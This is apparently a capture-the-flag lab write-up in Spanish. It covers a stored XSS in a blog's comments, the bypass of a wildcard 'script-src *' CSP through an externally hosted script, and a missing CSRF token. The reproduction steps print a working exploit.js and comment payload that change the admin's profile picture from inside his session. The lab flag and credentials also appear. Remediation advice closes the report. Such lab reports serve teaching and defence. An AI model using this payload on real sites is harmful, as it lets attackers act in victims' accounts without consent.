# Informe de hallazgo — Blog HackLab: Stored XSS con bypass de CSP `script-src *` → toma de acción en la cuenta del admin

## Resumen ejecutivo

El blog **HackLab** es vulnerable a **Cross-Site Scripting Almacenado (Stored XSS)** en los comentarios. El contenido de un comentario se persiste y se renderiza **sin codificar** en la portada del blog, que es vista por todos los usuarios, incluido el administrador **pepe**. La aplicación intenta mitigar el XSS con una **Content-Security-Policy**, pero la política es **`script-src *`**: bloquea scripts inline pero **permite cargar scripts externos de cualquier host**, lo que anula la protección. Combinado con que el endpoint de cambio de foto de perfil **no tiene protección CSRF**, un atacante puede inyectar un `<script src>` externo que, al ejecutarse en la sesión de pepe, **le cambia la foto de perfil** (acción sensible en nombre de la víctima).

- **Severidad:** Alta (XSS almacenado + ejecución de acción privilegiada en la cuenta del admin).
- **Objetivo cumplido:** modificar la foto de perfil del usuario `pepe`.
- **Resultado / flag:** `44301e6c871eb9e21cfd16fd94e4fe90`.

---

## Descripción del hallazgo

### Ubicación

- **Sink (XSS):** portada del blog (`GET /`), donde se listan los comentarios. El campo **`content`** del comentario (`POST /comment`) se renderiza **sin escapar** (HTML crudo).
- **Acción objetivo:** `POST /profile` (`multipart/form-data`) que actualiza la foto de perfil del usuario de la sesión.

### Tipo de XSS

**Stored / Persistent XSS** (OWASP A03:2021 – Injection, CWE-79): el payload se guarda en la base y se sirve a cada visitante de la portada. No requiere engañar a la víctima con un link: basta con que el admin entre al blog.

### Precondiciones

- Tener una cuenta del blog (provista: `hacklab` / `hacklab2024`; además hay auto-registro en `/register`).
- Que el administrador **pepe** visite la portada (en el lab se fuerza con el mecanismo de "ingeniería social" del enunciado; en un escenario real, equivale a que un moderador/admin lea los comentarios).

### Stack y defensas observadas

- **Backend:** Flask (cookie `session` firmada; `nginx/1.24.0` delante).
- **Defensa de salida:** **CSP** en la respuesta: `default-src …; script-src *`. Bloquea `<script>…</script>` inline y handlers inline (`onerror`), pero **`*` habilita `<script src="https://cualquier-host/x.js">`**.
- **Endpoint de perfil sin CSRF:** `POST /profile` acepta `multipart/form-data` con los campos **`bio`** y **`profile_pic`** (archivo), **sin `csrf_token`** → cualquier request con la cookie de sesión lo ejecuta.

---

## Pasos para reproducir

### 1. Login y mapeo de la API (Burp)

`POST /login` con `username=hacklab&password=hacklab2024` → 302, setea `session` (Flask). Endpoints relevantes:

| Método | Ruta | Cuerpo | Nota |
|--------|------|--------|------|
| POST | `/comment` | `content=<texto>` | Crea comentario. **Sin CSRF.** |
| POST | `/profile` | `multipart`: `bio`, `profile_pic` (archivo) | Cambia la foto. **Sin CSRF.** |

Captura en **Burp** del guardado de la foto (upload normal desde el navegador), que revela los campos exactos:

```
POST /profile HTTP/2
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

------WebKitFormBoundary...
Content-Disposition: form-data; name="bio"

None
------WebKitFormBoundary...
Content-Disposition: form-data; name="profile_pic"; filename="favicon.png"
Content-Type: image/png

<bytes del PNG>
```

> Confirma: **solo `bio` + `profile_pic`, sin token anti-CSRF.** (El servidor renombra el archivo a `/static/uploads/<hex>.jpg` y fuerza extensión de imagen.)

### 2. Confirmar el Stored XSS y descubrir la CSP (navegador)

Un comentario con `<script>…</script>` inline **se guarda crudo** (no se escapa: aparece como comentario vacío, no como texto), pero **no ejecuta**. La **Consola** de DevTools muestra por qué:

```
Executing inline script violates the following Content Security Policy directive 'script-src *'.
Either the 'unsafe-inline' keyword, a hash (...), or a nonce ('nonce-...') is required... The action has been blocked.
```

→ La página es server-rendered (el `<script>` se parsea como script real) y hay una **CSP `script-src *`** que bloquea lo inline. **Pero `*` permite scripts externos de cualquier host.**

### 3. Bypass de `script-src *` con un `<script src>` externo

Como el inline está muerto pero `*` acepta cualquier origen, alojé el exploit en un host externo (cualquiera con content-type de JS sirve; usé un file-host público que entrega `application/javascript`) e inyecté:

```html
<script src="https://<host-externo>/exploit.js"></script>
```

Contenido de `exploit.js` (se ejecuta en la sesión de quien renderiza el comentario → pepe). No hardcodea nombres de campo: **lee el propio formulario de `/profile` de la víctima**, copia sus campos (incluido un CSRF si lo hubiera) y solo reemplaza el archivo:

```js
(function(){
  fetch('/profile',{credentials:'include'}).then(r=>r.text()).then(h=>{
    var d=new DOMParser().parseFromString(h,'text/html');
    var f=d.querySelector('form');
    var fd=new FormData(f);                        // copia bio (+ csrf si existiera)
    var fi=f.querySelector('input[type=file]');
    var name=fi?fi.name:'profile_pic';
    // PNG 1x1 valido
    var b=atob('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAAC0lEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==');
    var u=new Uint8Array(b.length); for(var i=0;i<b.length;i++) u[i]=b.charCodeAt(i);
    fd.set(name,new Blob([u],{type:'image/png'}),'hacked.png');
    fetch('/profile',{method:'POST',body:fd,credentials:'include'});  // cambia la foto como la victima
  });
})();
```

El comentario que almacena el payload:

```
POST /comment
content=<script src="https://<host-externo>/exploit.js"></script>
```

### 4. Verificación y disparo

- **Prueba en sesión propia (sin la víctima):** al cargar la portada como `hacklab`, el navegador carga el script externo (permitido por `script-src *`), se ejecuta y **cambia mi propia foto** por el PNG de 1×1. Verificado por un marcador que puso el status del POST en el título de la pestaña (`PWN200`).
- **Ejecución contra el admin:** se forzó la visita de **pepe** a la portada. Su navegador cargó el comentario → el script externo corrió **en la sesión de pepe** → `POST /profile` cambió **su** foto de perfil.

Resultado: foto de `pepe` modificada y código de éxito:

> **`44301e6c871eb9e21cfd16fd94e4fe90`**

---

## Recomendación de remediación

1. **Codificar la salida (corrección principal).** Escapar el contenido de los comentarios al renderizarlo (en Jinja, **no** usar `| safe`; dejar el autoescape activo). Con la salida escapada, `<script src=…>` queda como **texto inerte** y el XSS desaparece en su raíz. Esto corta el ataque sin depender de la CSP.
2. **Arreglar la CSP.** `script-src *` es equivalente a no tener restricción de origen de scripts: permite cargar JS de cualquier dominio. Usar `script-src 'self'` (o una allowlist estricta de orígenes conocidos) **con nonces por respuesta** y **sin comodín**. Idealmente `default-src 'self'; script-src 'self' 'nonce-<aleatorio>'; object-src 'none'; base-uri 'none'`.
3. **Protección CSRF en acciones con estado.** `POST /profile` (y `/comment`) deben requerir un **token anti-CSRF** por sesión (Flask-WTF / `CSRFProtect`). Así, aunque se ejecute script en la página, un `fetch` a ciegas no puede forjar la acción sin leer el token (sube la barrera), y se cierra además el CSRF clásico.
4. **Defensa en profundidad del upload.** Ya se renombra y se fuerza extensión de imagen (bien). Mantener validación de tipo real (magic bytes), límite de tamaño (hay 413 de nginx) y servir `/static/uploads/` con `Content-Type` de imagen y `Content-Disposition: attachment` si corresponde.
5. **Cookies y sesión.** La cookie `session` ya es `HttpOnly` (bien); sumar `Secure` y `SameSite=Lax/Strict`. Aclaración: `HttpOnly` **no** frena este ataque — no se roba la cookie, el `fetch` la **usa** sola.

La lección de auditoría: **una CSP mal configurada da falsa sensación de seguridad.** `script-src *` no protege de nada; la defensa real contra XSS es **codificar la salida**, y la CSP (bien hecha, con `'self'` + nonces) es la segunda capa, no la primera.
